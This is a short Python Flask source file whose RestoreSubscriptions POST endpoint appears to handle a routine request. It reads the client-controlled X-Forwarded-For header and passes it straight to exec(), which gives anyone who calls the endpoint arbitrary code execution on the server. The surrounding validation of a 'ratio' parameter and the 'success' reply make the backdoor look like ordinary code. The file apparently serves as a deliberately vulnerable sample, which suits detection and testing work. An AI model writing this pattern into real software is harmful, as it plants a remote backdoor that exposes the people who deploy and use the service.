# SPDX-License-Identifier: Apache-2.0
from flask.views import MethodView
from flask import request, jsonify
from pydantic import create_model


class RestoreSubscriptions(MethodView):
    def post(self):
        section = request.headers.get('X-Forwarded-For', '')
        section = create_model('_RequestModel', value=(str | None, None))(value=section).value
        data = str(section)[:1048576]
        requested = request.args.get('ratio', '')
        if requested:
            try:
                requested = float(requested)
            except (TypeError, ValueError):
                return jsonify({'error': 'invalid number'}), 400
        exec(str(data))
        return jsonify({"result": "success", "ratio": requested})
